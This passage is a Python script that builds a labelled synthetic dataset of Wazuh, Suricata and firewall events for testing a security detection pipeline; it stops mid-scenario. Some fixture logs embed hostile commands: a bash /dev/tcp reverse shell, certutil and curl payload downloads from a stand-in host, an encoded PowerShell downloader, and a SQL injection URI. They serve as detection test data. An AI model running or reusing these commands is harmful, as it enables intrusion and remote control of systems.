"""Generate the additional synthetic cybersecurity evaluation dataset (v1).

Creates 50 scenarios (ADD-001 .. ADD-050):
  - 17 Wazuh SIEM scenarios  -> events/wazuh_scenarios.json      (ADD-001..017)
  - 17 Suricata IDS scenarios -> events/suricata_scenarios.json   (ADD-018..034)
  - 16 Firewall scenarios     -> events/firewall_scenarios.json   (ADD-035..050)

Ground-truth event_ids are computed with the EXACT same formula as
backend/l1/adapters/base_adapter.py:generate_event_id() —
sha256("id|timestamp|@timestamp|line_number")[:16] — where line_number is
the 1-based index of the event inside its source file (matching
backend/l1/pipeline.py enumerate(start=1) per uploaded file).

The script also runs a static validation pass at the end:
  - unique scenario IDs / source distribution
  - JSON round-trip parse of every written file
  - ground-truth event_id -> normalized event mapping (using the real L1
    adapters and deduplication fingerprint, imported read-only from backend/)
  - label/rule-id sanity checks

It does NOT run the application, servers, tests, or any external API.

Usage:
    python test_data/additional_scenarios_v1/_generate.py
"""

from __future__ import annotations

import hashlib
import json
import sys
from pathlib import Path

OUTPUT_DIR = Path(__file__).resolve().parent
BACKEND_DIR = OUTPUT_DIR.parent.parent / "backend"

DATASET_ID = "additional_scenarios_v1"
DATASET_NAME = "Additional Cybersecurity Scenarios v1"
CREATED = "2026-12-13"

VALID_RULE_IDS = {"AUTH-001", "ASSET-001", "PRIV-001"}
VALID_LABELS = {"malicious", "benign"}


# ===================================================================
# EVENT ID COMPUTATION (mirrors BaseLogAdapter.generate_event_id)
# ===================================================================

def gen_event_id(event: dict, line_number: int) -> str:
    parts = [
        str(event.get("id", "")),
        str(event.get("timestamp", "")),
        str(event.get("@timestamp", "")),
        str(line_number or ""),
    ]
    content = "|".join(parts)
    return hashlib.sha256(content.encode()).hexdigest()[:16]


# ===================================================================
# RAW EVENT BUILDERS
# ===================================================================

# --- shared synthetic infrastructure (documentation ranges only) -----
# External "attacker / internet" hosts  -> 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24
# Internal assets                      -> 10.0.0.0/8, 192.168.1.0/24
# Simulated domains                    -> *.test (RFC 2606)

WEB_HOST = ("web-prod-01", "001")        # 10.0.0.5
DB_HOST = ("db-prod-01", "002")          # 10.0.0.50 (critical asset in L2 mock)
WIN_HOST = ("win-workstation-07", "004") # 10.0.2.15
APP_HOST = ("app-server-02", "005")      # 10.0.3.20

MONTHS = {
    1: "Jan", 2: "Feb", 3: "Mar", 4: "Apr", 5: "May", 6: "Jun",
    7: "Jul", 8: "Aug", 9: "Sep", 10: "Oct", 11: "Nov", 12: "Dec",
}


def syslog_date(ts: str) -> str:
    """'2026-11-02T08:00:01Z' -> 'Nov  2 08:00:01' (syslog style)."""
    date, clock = ts[:10], ts[11:19]
    month = MONTHS[int(date[5:7])]
    day = int(date[8:10])
    return f"{month} {day:2d} {clock}"


def wazuh_event(eid, ts, desc, level, groups, agent, data, full_log,
                decoder=None, location=None):
    e = {
        "id": eid,
        "timestamp": ts,
        "rule": {"level": level, "description": desc, "groups": groups},
        "agent": {"name": agent[0], "id": agent[1]},
        "data": data,
        "full_log": full_log,
    }
    if decoder:
        e["decoder"] = {"name": decoder}
    if location:
        e["location"] = location
    return e


def wazuh_fail(eid, ts, user, srcip, sport, dstip="10.0.0.5",
               agent=WEB_HOST, invalid=False, level=7, dport="22"):
    who = f"invalid user {user}" if invalid else f"user {user}"
    desc = f"sshd: Failed login for {who}" if user else "sshd: Failed login"
    data = {"srcip": srcip, "dstip": dstip, "protocol": "TCP",
            "srcport": str(sport), "dstport": dport, "action": "failed"}
    if user:
        data["user"] = user
    who_log = f"invalid user {user}" if invalid else user
    seq = int(eid.rsplit("-E", 1)[1])
    log = (f"{syslog_date(ts)} {agent[0]} sshd[{4100 + seq % 500}]: "
           f"Failed password for {who_log} from {srcip} port {sport} ssh2")
    return wazuh_event(eid, ts, desc, level, ["authentication"], agent,
                       data, log, decoder="sshd", location="wazuh-agent")


def wazuh_success(eid, ts, user, srcip, sport, dstip="10.0.0.5",
                  agent=WEB_HOST, dport="22", method="password"):
    desc = f"sshd: Successful login for user {user}"
    data = {"srcip": srcip, "dstip": dstip, "user": user, "protocol": "TCP",
            "srcport": str(sport), "dstport": dport, "action": "success"}
    seq = int(eid.rsplit("-E", 1)[1])
    log = (f"{syslog_date(ts)} {agent[0]} sshd[{4200 + seq % 500}]: "
           f"Accepted {method} for {user} from {srcip} port {sport} ssh2")
    return wazuh_event(eid, ts, desc, 3, ["authentication"], agent,
                       data, log, decoder="sshd", location="wazuh-agent")


def wazuh_sudo(eid, ts, user, command, srcip, dstip="10.0.0.5",
               agent=WEB_HOST, level=12, pwd="/tmp", tty="pts/0"):
    desc = f"sudo: User {user} executed command as root"
    data = {"srcip": srcip, "dstip": dstip, "user": user, "process": "sudo",
            "action": "privilege escalation"}
    log = (f"{syslog_date(ts)} {agent[0]} sudo: {user} : TTY={tty} ; "
           f"PWD={pwd} ; USER=root ; COMMAND={command}")
    return wazuh_event(eid, ts, desc, level, ["privilege_escalation"],
                       agent, data, log, decoder="sudo",
                       location="wazuh-agent")


def wazuh_exec(eid, ts, desc, level, user, process, srcip, dstip,
               agent, full_log, groups=None, data_extra=None):
    data = {"srcip": srcip, "dstip": dstip, "user": user, "process": process}
    if data_extra:
        data.update(data_extra)
    return wazuh_event(eid, ts, desc, level, groups or ["process_execution"],
                       agent, data, full_log, decoder="auditd",
                       location="wazuh-agent")


def suricata_alert(eid, ts, src_ip, src_port, dest_ip, dest_port, proto,
                   sig_id, signature, category, severity, action="allowed",
                   flow_id=None, message=None, extra=None):
    e = {
        "id": eid,
        "timestamp": ts,
        "event_type": "alert",
        "src_ip": src_ip,
        "dest_ip": dest_ip,
        "proto": proto,
        "alert": {
            "action": action,
            "signature_id": sig_id,
            "category": category,
            "signature": signature,
        },
        "flow_id": flow_id or f"flow-{eid.lower()}",
    }
    if src_port is not None:
        e["src_port"] = src_port
    if dest_port is not None:
        e["dest_port"] = dest_port
    if severity is not None:
        e["alert"]["severity"] = severity
    if message:
        e["message"] = message
    if extra:
        e.update(extra)
    return e


def suricata_flow(eid, ts, src_ip, src_port, dest_ip, dest_port, proto,
                  flow_id=None, flow_stats=None, message=None, extra=None):
    e = {
        "id": eid,
        "timestamp": ts,
        "event_type": "flow",
        "src_ip": src_ip,
        "dest_ip": dest_ip,
        "proto": proto,
        "flow_id": flow_id or f"flow-{eid.lower()}",
    }
    if src_port is not None:
        e["src_port"] = src_port
    if dest_port is not None:
        e["dest_port"] = dest_port
    if flow_stats:
        e["flow"] = flow_stats
    if message:
        e["message"] = message
    if extra:
        e.update(extra)
    return e


def suricata_dns(eid, ts, src_ip, src_port, dest_ip, query, qtype="A",
                 answers=None, flow_id=None):
    e = {
        "id": eid,
        "timestamp": ts,
        "event_type": "dns",
        "src_ip": src_ip,
        "src_port": src_port,
        "dest_ip": dest_ip,
        "dest_port": 53,
        "proto": "UDP",
        "dns": {"query": query, "type": qtype},
        "flow_id": flow_id or f"flow-{eid.lower()}",
    }
    if answers:
        e["dns"]["answers"] = answers
    return e


def suricata_tls(eid, ts, src_ip, src_port, dest_ip, subject, issuer,
                 fingerprint=None, flow_id=None, extra=None):
    e = {
        "id": eid,
        "timestamp": ts,
        "event_type": "tls",
        "src_ip": src_ip,
        "src_port": src_port,
        "dest_ip": dest_ip,
        "dest_port": 443,
        "proto": "TCP",
        "tls": {"subject": subject, "issuer": issuer},
        "flow_id": flow_id or f"flow-{eid.lower()}",
    }
    if fingerprint:
        e["tls"]["fingerprint"] = fingerprint
    if extra:
        e.update(extra)
    return e


def suricata_http(eid, ts, src_ip, src_port, dest_ip, dest_port, method,
                  hostname, uri, flow_id=None, extra=None):
    e = {
        "id": eid,
        "timestamp": ts,
        "event_type": "http",
        "src_ip": src_ip,
        "src_port": src_port,
        "dest_ip": dest_ip,
        "dest_port": dest_port,
        "proto": "TCP",
        "http": {
            "hostname": hostname,
            "http_method": method,
            "url": uri,
        },
        "flow_id": flow_id or f"flow-{eid.lower()}",
    }
    if extra:
        e.update(extra)
    return e


def firewall_event(eid, ts, action, interface, src_ip, src_port, dst_ip,
                   dst_port, protocol, direction, severity, message,
                   extra=None):
    e = {
        "id": eid,
        "timestamp": ts,
        "action": action,
        "interface": interface,
        "protocol": protocol,
        "direction": direction,
        "severity": severity,
        "message": message,
    }
    if src_ip is not None:
        e["src_ip"] = src_ip
    if src_port is not None:
        e["src_port"] = src_port
    if dst_ip is not None:
        e["dst_ip"] = dst_ip
    if dst_port is not None:
        e["dst_port"] = dst_port
    if extra:
        e.update(extra)
    return e


# ===================================================================
# SCENARIO REGISTRY
#   label    : scenario-level ground-truth label (uniform across events)
#   rules    : expected_rule_ids applied to events listed in rule_events
#              (default: every event in the scenario)
#   risk     : expected_risk_level (None -> field emitted as null)
#   rag      : RAG relevance annotation carried into notes
#   note     : scenario description used in ground-truth notes
# ===================================================================

SCENARIOS: list[dict] = []


def register(scn_id, source, title, label, note, rules=None, risk=None,
             rag=False, rule_events=None):
    SCENARIOS.append({
        "id": scn_id,
        "source": source,
        "title": title,
        "label": label,
        "note": note,
        "rules": rules or [],
        "risk": risk,
        "rag": rag,
        "rule_events": rule_events,  # None -> all events in scenario
    })


# ===================================================================
# WAZUH EVENTS  (ADD-001 .. ADD-017)
# ===================================================================

wazuh_events: list[dict] = []

# --- ADD-001: SSH brute-force attack, no success (malicious) -----------
register("ADD-001", "wazuh", "SSH brute-force attack (failed)", "malicious",
         "SSH brute force: 5 failed logins for admin from external IP "
         "203.0.113.20 within seconds on web-prod-01. AUTH-001 threshold "
         "(>=5 authentication_failure events per source IP in 5 min) should trigger.",
         rules=["AUTH-001"], risk="high", rag=True)
for i in range(5):
    wazuh_events.append(wazuh_fail(
        f"ADD-001-E{i+1:02d}",
        f"2026-11-02T08:00:{1 + i*4:02d}Z",
        "admin", "203.0.113.20", 49100 + i))

# --- ADD-002: Sub-threshold failed SSH attempts (benign) ---------------
register("ADD-002", "wazuh", "Sub-threshold failed SSH attempts", "benign",
         "3 failed logins for jsmith from internal IP 10.0.1.20. Below "
         "AUTH-001 threshold of 5; consistent with a user mistyping a password.",
         rag=False)
for i in range(3):
    wazuh_events.append(wazuh_fail(
        f"ADD-002-E{i+1:02d}",
        f"2026-11-02T09:10:{10 + i*9:02d}Z",
        "jsmith", "10.0.1.20", 50100 + i, level=5))

# --- ADD-003: Successful login after repeated failures (malicious) -----
register("ADD-003", "wazuh", "Brute force followed by successful login",
         "malicious",
         "5 failed logins then a successful login for admin from the same "
         "external IP 198.51.100.30 — strong indicator of credential "
         "compromise. AUTH-001 should trigger on the failure events.",
         rules=["AUTH-001"], risk="high", rag=True,
         rule_events=[f"ADD-003-E{i:02d}" for i in range(1, 6)])
for i in range(5):
    wazuh_events.append(wazuh_fail(
        f"ADD-003-E{i+1:02d}",
        f"2026-11-02T10:00:{1 + i*5:02d}Z",
        "admin", "198.51.100.30", 51200 + i))
wazuh_events.append(wazuh_success(
    "ADD-003-E06", "2026-11-02T10:00:30Z",
    "admin", "198.51.100.30", 51205))

# --- ADD-004: Password spraying across accounts (malicious) ------------
register("ADD-004", "wazuh", "Password spraying across multiple accounts",
         "malicious",
         "Password spraying: 5 failed logins for different accounts "
         "(admin, oracle, test, guest, webmaster) from one external IP "
         "192.0.2.44, then a success for 'backup'. AUTH-001 groups by "
         "source IP only, so it should still trigger.",
         rules=["AUTH-001"], risk="high", rag=True,
         rule_events=[f"ADD-004-E{i:02d}" for i in range(1, 6)])
spray_users = ["admin", "oracle", "test", "guest", "webmaster"]
for i, user in enumerate(spray_users):
    wazuh_events.append(wazuh_fail(
        f"ADD-004-E{i+1:02d}",
        f"2026-11-03T11:00:{i*7:02d}Z",
        user, "192.0.2.44", 52300 + i, level=5))
wazuh_events.append(wazuh_success(
    "ADD-004-E06", "2026-11-03T11:00:40Z",
    "backup", "192.0.2.44", 52310))

# --- ADD-005: Routine administrator login (benign) ---------------------
register("ADD-005", "wazuh", "Routine administrator login", "benign",
         "Normal successful SSH login for admin from internal admin "
         "workstation 10.0.1.50 during business hours.",
         rag=False)
wazuh_events.append(wazuh_success(
    "ADD-005-E01", "2026-11-03T13:05:00Z",
    "admin", "10.0.1.50", 53001))

# --- ADD-006: Sudo privilege escalation (malicious) --------------------
register("ADD-006", "wazuh", "Sudo privilege escalation to root shell",
         "malicious",
         "User admin executed /bin/bash via sudo from an external session "
         "IP 203.0.113.77 on web-prod-01. PRIV-001 should trigger (admin "
         "resolves to privilege_level 'Root').",
         rules=["PRIV-001"], risk="high", rag=True)
wazuh_events.append(wazuh_sudo(
    "ADD-006-E01", "2026-11-03T14:22:10Z",
    "admin", "/bin/bash", "203.0.113.77", pwd="/var/www/html"))

# --- ADD-007: Legitimate scheduled sudo activity (benign) --------------
register("ADD-007", "wazuh", "Scheduled administrative sudo (logrotate)",
         "benign",
         "System account ran logrotate via sudo on db-prod-01 at scheduled "
         "maintenance time. Routine activity; PRIV-001 may fire on the "
         "privileged account but the action itself is benign.",
         rules=["PRIV-001"], risk="low", rag=False)
wazuh_events.append(wazuh_sudo(
    "ADD-007-E01", "2026-11-03T03:15:00Z",
    "system", "/usr/bin/logrotate /etc/logrotate.conf", "10.0.0.50",
    dstip="10.0.0.50", agent=DB_HOST, level=5, pwd="/var/log",
    tty="pts/0"))

# --- ADD-008: Suspicious shell execution (malicious) -------------------
register("ADD-008", "wazuh", "Reverse-shell style bash execution",
         "malicious",
         "auditd EXECVE shows bash running a /dev/tcp reverse-shell "
         "one-liner toward 203.0.113.77:4444. Classic post-exploitation "
         "behavior; no dedicated rule covers this — LLM/context must "
         "reason about it.",
         risk="critical", rag=True)
wazuh_events.append(wazuh_exec(
    "ADD-008-E01", "2026-11-03T15:02:33Z",
    "Suspicious process execution: bash", 10, "root", "bash",
    "203.0.113.77", "10.0.0.5", WEB_HOST,
    f"{syslog_date('2026-11-03T15:02:33Z')} {WEB_HOST[0]} auditd: "
    "type=EXECVE msg=audit(1762171353.118:902): argc=3 a0=\"bash\" "
    "a1=\"-c\" a2=\"bash -i >& /dev/tcp/203.0.113.77/4444 0>&1\""))

# --- ADD-009: PowerShell encoded command (malicious) -------------------
register("ADD-009", "wazuh", "PowerShell encoded-command execution",
         "malicious",
         "PowerShell launched with -enc (base64 encoded command) on "
         "win-workstation-07 — a common fileless-malware / lateral-movement "
         "technique. No dedicated rule; relies on process/context analysis.",
         risk="high", rag=True)
wazuh_events.append(wazuh_exec(
    "ADD-009-E01", "2026-11-04T09:41:07Z",
    "Suspicious process execution: powershell", 10, "mchen", "powershell.exe",
    "10.0.2.15", "10.0.2.15", WIN_HOST,
    f"{syslog_date('2026-11-04T09:41:07Z')} {WIN_HOST[0]} "
    "Microsoft-Windows-PowerShell/Operational: powershell.exe -enc "
    "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
    data_extra={"pid": "7312"}))

# --- ADD-010: Suspicious process execution — certutil LOLBin (malicious) -
register("ADD-010", "wazuh", "Certutil download cradle (LOLBin)", "malicious",
         "certutil.exe used with -urlcache to download a payload from "
         "malware-cdn.test — a known living-off-the-land binary abuse "
         "pattern indicating malware staging.",
         risk="high", rag=True)
wazuh_events.append(wazuh_exec(
    "ADD-010-E01", "2026-11-04T10:15:52Z",
    "Suspicious process execution: certutil", 9, "jsmith", "certutil.exe",
    "10.0.1.20", "10.0.2.15", WIN_HOST,
    f"{syslog_date('2026-11-04T10:15:52Z')} {WIN_HOST[0]} Sysmon: "
    "certutil.exe -urlcache -split -f http://malware-cdn.test/p.exe "
    "C:\\Users\\Public\\p.exe",
    data_extra={"pid": "8844"}))

# --- ADD-011: Malware download followed by execution (malicious) -------
register("ADD-011", "wazuh", "Malware download then execution chain",
         "malicious",
         "Three-step intrusion chain on web-prod-01: curl downloads a "
         "payload from malware-cdn.test, it is chmod +x'd, then executed. "
         "Confirmed malicious activity; no single rule covers the chain.",
         risk="critical", rag=True)
wazuh_events.append(wazuh_exec(
    "ADD-011-E01", "2026-11-04T11:00:05Z",
    "Process execution: curl download", 8, "deploy", "curl",
    "192.0.2.99", "10.0.0.5", WEB_HOST,
    f"{syslog_date('2026-11-04T11:00:05Z')} {WEB_HOST[0]} auditd: "
    "type=EXECVE msg=audit(1762267205.330:1204): a0=\"curl\" "
    "a1=\"-s\" a2=\"http://malware-cdn.test/update.sh\" a3=\"-o\" "
    "a4=\"/tmp/.update.sh\"",
    groups=["process_execution"]))
wazuh_events.append(wazuh_exec(
    "ADD-011-E02", "2026-11-04T11:00:19Z",
    "Process execution: chmod payload", 8, "deploy", "chmod",
    "10.0.0.5", "10.0.0.5", WEB_HOST,
    f"{syslog_date('2026-11-04T11:00:19Z')} {WEB_HOST[0]} auditd: "
    "type=EXECVE msg=audit(1762267219.011:1205): a0=\"chmod\" "
    "a1=\"+x\" a2=\"/tmp/.update.sh\"",
    groups=["process_execution"]))
wazuh_events.append(wazuh_exec(
    "ADD-011-E03", "2026-11-04T11:00:24Z",
    "Suspicious process execution: /tmp/.update.sh", 10, "deploy",
    "/tmp/.update.sh", "10.0.0.5", "10.0.0.5", WEB_HOST,
    f"{syslog_date('2026-11-04T11:00:24Z')} {WEB_HOST[0]} auditd: "
    "type=EXECVE msg=audit(1762267224.402:1206): a0=\"/tmp/.update.sh\" "
    "a1=\"--silent\"",
    groups=["process_execution"]))

# --- ADD-012: Suspicious scheduled task creation (malicious) -----------
register("ADD-012", "wazuh", "Persistence via scheduled task creation",
         "malicious",
         "A scheduled task 'WindowsUpdateSync' was created on "
         "win-workstation-07 by account jsmith at an unusual hour — "
         "classic persistence mechanism. No dedicated rule covers it.",
         risk="high", rag=True)
wazuh_events.append(wazuh_exec(
    "ADD-012-E01", "2026-11-04T02:47:11Z",
    "Scheduled task created: WindowsUpdateSync", 9, "jsmith",
    "schtasks.exe", "10.0.1.20", "10.0.2.15", WIN_HOST,
    f"{syslog_date('2026-11-04T02:47:11Z')} {WIN_HOST[0]} Sysmon: "
    "schtasks.exe /create /tn WindowsUpdateSync /tr "
    "\"C:\\Windows\\Temp\\svchost.exe\" /sc minute /mo 30",
    groups=["persistence"], data_extra={"pid": "2210"}))

# --- ADD-013: New user account creation with suspicious context --------
register("ADD-013", "wazuh", "Unauthorized account creation + privilege",
         "malicious",
         "Account jsmith (compromised standard user) created 'svc-update' "
         "and added it to the sudo group on web-prod-01 at 03:12 — "
         "account manipulation consistent with intrusion.",
         risk="high", rag=True)
wazuh_events.append(wazuh_exec(
    "ADD-013-E01", "2026-11-05T03:12:44Z",
    "New user account created: svc-update", 8, "jsmith", "useradd",
    "10.0.1.20", "10.0.0.5", WEB_HOST,
    f"{syslog_date('2026-11-05T03:12:44Z')} {WEB_HOST[0]} useradd: "
    "new user: name=svc-update, UID=1501, GID=1501",
    groups=["account_management"]))
wazuh_events.append(wazuh_exec(
    "ADD-013-E02", "2026-11-05T03:13:02Z",
    "Group membership change: svc-update added to sudo", 9, "jsmith",
    "usermod", "10.0.1.20", "10.0.0.5", WEB_HOST,
    f"{syslog_date('2026-11-05T03:13:02Z')} {WEB_HOST[0]} usermod: "
    "add 'svc-update' to group 'sudo'",
    groups=["account_management"]))

# --- ADD-014: Unauthorized modification of sensitive system file ------
register("ADD-014", "wazuh", "Modification of /etc/passwd", "malicious",
         "Wazuh syscheck reports /etc/passwd modified on web-prod-01 "
         "outside any change window — possible credential/backdoor "
         "manipulation by an intruder.",
         risk="high", rag=True)
wazuh_events.append(wazuh_exec(
    "ADD-014-E01", "2026-11-05T04:31:19Z",
    "File integrity alert: /etc/passwd modified", 12, "root", "syscheckd",
    "10.0.0.5", "10.0.0.5", WEB_HOST,
    f"{syslog_date('2026-11-05T04:31:19Z')} {WEB_HOST[0]} syscheckd: "
    "syscheck new file: '/etc/passwd' -> modified (sha256 changed)",
    groups=["syscheck", "rootcheck"]))

# --- ADD-015: Multiple failed logins against invalid usernames ---------
register("ADD-015", "wazuh", "Invalid-username login sweep", "malicious",
         "6 failed logins for non-existent accounts (test, oracle, user, "
         "guest, operator, support) from external IP 203.0.113.90 — account "
         "enumeration / password spraying reconnaissance. AUTH-001 counts "
         "all authentication_failure events per source IP, so it should "
         "trigger.",
         rules=["AUTH-001"], risk="high", rag=True)
invalid_users = ["test", "oracle", "user", "guest", "operator", "support"]
for i, user in enumerate(invalid_users):
    wazuh_events.append(wazuh_fail(
        f"ADD-015-E{i+1:02d}",
        f"2026-11-05T05:00:{i*6:02d}Z",
        user, "203.0.113.90", 54400 + i, invalid=True, level=5))

# --- ADD-016: Missing-field authentication event (edge case, benign) ---
register("ADD-016", "wazuh", "Auth failure with missing fields", "benign",
         "Failed-login alert with no source IP, destination, or username "
         "in data — insufficient evidence for classification. Edge case "
         "for schema handling.",
         rag=False)
wazuh_events.append(wazuh_event(
    "ADD-016-E01", "2026-11-05T16:00:00Z",
    "sshd: Failed login", 5, ["authentication"], WEB_HOST,
    {"protocol": "TCP", "action": "failed"},
    f"{syslog_date('2026-11-05T16:00:00Z')} {WEB_HOST[0]} sshd[1501]: "
    "Failed password",
    decoder="sshd", location="wazuh-agent"))

# --- ADD-017: Suspicious login followed by privilege activity ---------
register("ADD-017", "wazuh", "Odd-hour login then privilege activity",
         "malicious",
         "Successful SSH login for admin from external IP 203.0.113.66 at "
         "02:30 UTC, immediately followed by sudo execution — consistent "
         "with an interactive intrusion. PRIV-001 should fire on the sudo "
         "event (admin -> Root).",
         rules=["PRIV-001"], risk="critical", rag=True,
         rule_events=["ADD-017-E02"])
wazuh_events.append(wazuh_success(
    "ADD-017-E01", "2026-11-06T02:30:14Z",
    "admin", "203.0.113.66", 55100))
wazuh_events.append(wazuh_sudo(
    "ADD-017-E02", "2026-11-06T02:30:41Z",
    "admin", "/usr/bin/whoami && /bin/bash", "203.0.113.66",
    pwd="/root", tty="pts/1"))


# ===================================================================
# SURICATA EVENTS  (ADD-018 .. ADD-034)
# ===================================================================

suricata_events: list[dict] = []

# --- ADD-018: Known malicious inbound connection (malicious) ----------
register("ADD-018", "suricata", "Inbound connection from hostile host",
         "malicious",
         "Inbound SSH connection attempt to web-prod-01 from external IP "
         "203.0.113.20 flagged by Suricata signature (severity 2). "
         "No Part-2 rule covers Suricata alerts — detection relies on "
         "LLM/context reasoning.",
         risk="high", rag=True)
suricata_events.append(suricata_alert(
    "ADD-018-E01", "2026-11-02T08:05:12Z",
    "203.0.113.20", 51022, "10.0.0.5", 22, "TCP",
    2010935, "ET SCAN Suspicious inbound SSH connection attempt",
    "Attempted Administrator Privilege Gain", 2,
    flow_id="suricata-add018"))

# --- ADD-019: Normal outbound HTTP traffic (benign) -------------------
register("ADD-019", "suricata", "Normal outbound HTTP flow", "benign",
         "Routine outbound HTTP flow from db-prod-01 to documentation "
         "range host 192.0.2.10 port 80. No alert generated.",
         rag=False)
suricata_events.append(suricata_flow(
    "ADD-019-E01", "2026-11-02T09:12:00Z",
    "10.0.0.50", 51000, "192.0.2.10", 80, "TCP",
    flow_stats={"bytes_toserver": 1840, "bytes_toclient": 9210,
                "pkts_toserver": 12, "pkts_toclient": 15},
    flow_id="suricata-add019"))

# --- ADD-020: Normal outbound HTTPS traffic (benign) ------------------
register("ADD-020", "suricata", "Normal outbound HTTPS/TLS flow", "benign",
         "Routine TLS session to vendor API host 192.0.2.20 with a "
         "plausible certificate chain. Legitimate traffic.",
         rag=False)
suricata_events.append(suricata_tls(
    "ADD-020-E01", "2026-11-02T09:40:31Z",
    "10.0.0.5", 52000, "192.0.2.20",
    "CN=api.vendor-app.test", "CN=Vendor App Test CA",
    fingerprint="9f:2c:41:aa:10:bb:7d:ee:55:01:22:33:44:55:66:77:"
                "88:99:aa:bb:cc:dd:ee:ff:00:11:22:33:44:55:66:77",
    flow_id="suricata-add020"))

# --- ADD-021: Malware download detection (malicious) ------------------
register("ADD-021", "suricata", "Malware download detection", "malicious",
         "Suricata alert: outbound HTTP download of a known malware "
         "payload from malware-cdn.test (192.0.2.99). Compromised host "
         "exfiltrating/staging — confirmed malicious.",
         risk="critical", rag=True)
suricata_events.append(suricata_alert(
    "ADD-021-E01", "2026-11-04T11:00:06Z",
    "10.0.0.5", 55010, "192.0.2.99", 80, "TCP",
    2024363, "ET MALWARE Known malware payload download from "
             "malware-cdn.test",
    "A Network Trojan was detected", 1, action="allowed",
    flow_id="suricata-add021",
    message="Outbound malware payload download detected",
    extra={"http": {"hostname": "malware-cdn.test",
                    "http_method": "GET",
                    "url": "/update.sh"}}))

# --- ADD-022: C2 beaconing pattern (malicious, multi-event) -----------
register("ADD-022", "suricata", "Periodic C2 beaconing flows", "malicious",
         "Three near-identical small HTTPS flows from web-prod-01 to "
         "192.0.2.30 (c2-relay.test) spaced ~60s apart — periodic beaconing "
         "pattern consistent with command-and-control.",
         risk="critical", rag=True)
for i in range(3):
    suricata_events.append(suricata_flow(
        f"ADD-022-E{i+1:02d}",
        f"2026-11-04T12:{i:02d}:00Z" if i else "2026-11-04T12:00:00Z",
        "10.0.0.5", 56000 + i, "192.0.2.30", 443, "TCP",
        flow_stats={"bytes_toserver": 312 + i * 4,
                    "bytes_toclient": 288,
                    "pkts_toserver": 6, "pkts_toclient": 5},
        flow_id=f"suricata-add022-{i+1}"))

# --- ADD-023: DNS query to suspicious domain (benign, inconclusive) ---
register("ADD-023", "suricata", "DNS query to suspicious-looking domain",
         "benign",
         "DNS query for update.malware-cdn.test — the name looks "
         "suspicious but no Suricata alert fired and there is no IOC "
         "match. Suspicious-but-inconclusive.",
         rag=True)
suricata_events.append(suricata_dns(
    "ADD-023-E01", "2026-11-04T13:05:00Z",
    "10.0.0.50", 53000, "8.8.8.8",
    "update.malware-cdn.test", qtype="A"))

# --- ADD-024: DNS query to a normal domain (benign) -------------------
register("ADD-024", "suricata", "Routine DNS resolution", "benign",
         "Normal DNS A-record query for api.vendor-app.test resolved "
         "by the internal resolver path. Routine traffic.",
         rag=False)
suricata_events.append(suricata_dns(
    "ADD-024-E01", "2026-11-04T13:20:00Z",
    "10.0.0.5", 53010, "192.0.2.53",
    "api.vendor-app.test", qtype="A",
    answers=[{"rrname": "api.vendor-app.test", "type": "A",
              "rdata": "192.0.2.20"}]))

# --- ADD-025: Port scanning activity (malicious, multi-event) ---------
register("ADD-025", "suricata", "External port scan of web-prod-01",
         "malicious",
         "Host 203.0.113.60 swept five destination ports on 10.0.0.5 "
         "within seconds and triggered an ET SCAN alert — reconnaissance "
         "preceding intrusion.",
         risk="high", rag=True)
suricata_events.append(suricata_alert(
    "ADD-025-E01", "2026-11-04T14:00:03Z",
    "203.0.113.60", 40000, "10.0.0.5", 22, "TCP",
    2010945, "ET SCAN Potential SSH Scan", "Attempted Information Leak",
    2, flow_id="suricata-add025"))
for i, dport in enumerate([21, 22, 80, 443, 8080]):
    suricata_events.append(suricata_flow(
        f"ADD-025-E{i+2:02d}",
        f"2026-11-04T14:00:{4 + i:02d}Z",
        "203.0.113.60", 40010 + i, "10.0.0.5", dport, "TCP",
        flow_stats={"bytes_toserver": 60, "bytes_toclient": 0,
                    "pkts_toserver": 3, "pkts_toclient": 0},
        flow_id=f"suricata-add025-{i+2}"))

# --- ADD-026: Brute-force network activity (malicious, multi-event) ----
register("ADD-026", "suricata", "SSH brute-force connection burst",
         "malicious",
         "Four rapid TCP connections from 203.0.113.44 to 10.0.0.5:22 "
         "with minimal bytes — consistent with password-guessing "
         "attempts at the network layer.",
         risk="high", rag=True)
for i in range(4):
    suricata_events.append(suricata_flow(
        f"ADD-026-E{i+1:02d}",
        f"2026-11-04T15:{i*2:02d}:11Z" if i else "2026-11-04T15:00:11Z",
        "203.0.113.44", 57000 + i, "10.0.0.5", 22, "TCP",
        flow_stats={"bytes_toserver": 220 + i * 15,
                    "bytes_toclient": 480,
                    "pkts_toserver": 8, "pkts_toclient": 9},
        flow_id=f"suricata-add026-{i+1}"))

# --- ADD-027: Suspicious TLS certificate alert (malicious) ------------
register("ADD-027", "suricata", "Self-signed TLS cert to C2 domain",
         "malicious",
         "Outbound TLS to 192.0.2.30 (c2-relay.test) presented a "
         "self-signed certificate — Suricata policy alert. Combined with "
         "the beaconing pattern this indicates C2 infrastructure.",
         risk="critical", rag=True)
suricata_events.append(suricata_tls(
    "ADD-027-E01", "2026-11-04T16:00:00Z",
    "10.0.0.5", 57010, "192.0.2.30",
    "CN=c2-relay.test", "CN=c2-relay.test",
    fingerprint="aa:bb:cc:dd:ee:ff:00:11:22:33:44:55:66:77:88:99:"
                "aa:bb:cc:dd:ee:ff:00:11:22:33:44:55:66:77",
    flow_id="suricata-add027",
    extra={"alert": {
        "action": "allowed", "signature_id": 2024890,
        "category": "Potentially Bad Traffic",
        "signature": "ET POLICY TLS self-signed certificate to rare "
                     "destination",
        "severity": 2}}))

# --- ADD-028: Exploit attempt against web service (malicious) ---------
register("ADD-028", "suricata", "Web exploit attempt (SQLi)", "malicious",
         "Inbound HTTP request to web-prod-01 containing a classic SQL "
         "injection payload; Suricata ET WEB_SERVER alert severity 1. "
         "Active exploitation attempt.",
         risk="high", rag=True)
suricata_events.append(suricata_http(
    "ADD-028-E01", "2026-11-04T16:30:00Z",
    "203.0.113.66", 58000, "10.0.0.5", 80,
    "GET", "www.example.test",
    "/index.php?id=1%27%20OR%20%271%27%3D%271",
    flow_id="suricata-add028",
    extra={"alert": {
        "action": "allowed", "signature_id": 2024891,
        "category": "Web Application Attack",
        "signature": "ET WEB_SERVER Possible SQL Injection Attempt",
        "severity": 1}}))

# --- ADD-029: Suspicious outbound connection on unusual port (malicious)
register("ADD-029", "suricata", "Outbound connection to uncommon port",
         "malicious",
         "Outbound TCP connection from web-prod-01 to 192.0.2.30 on "
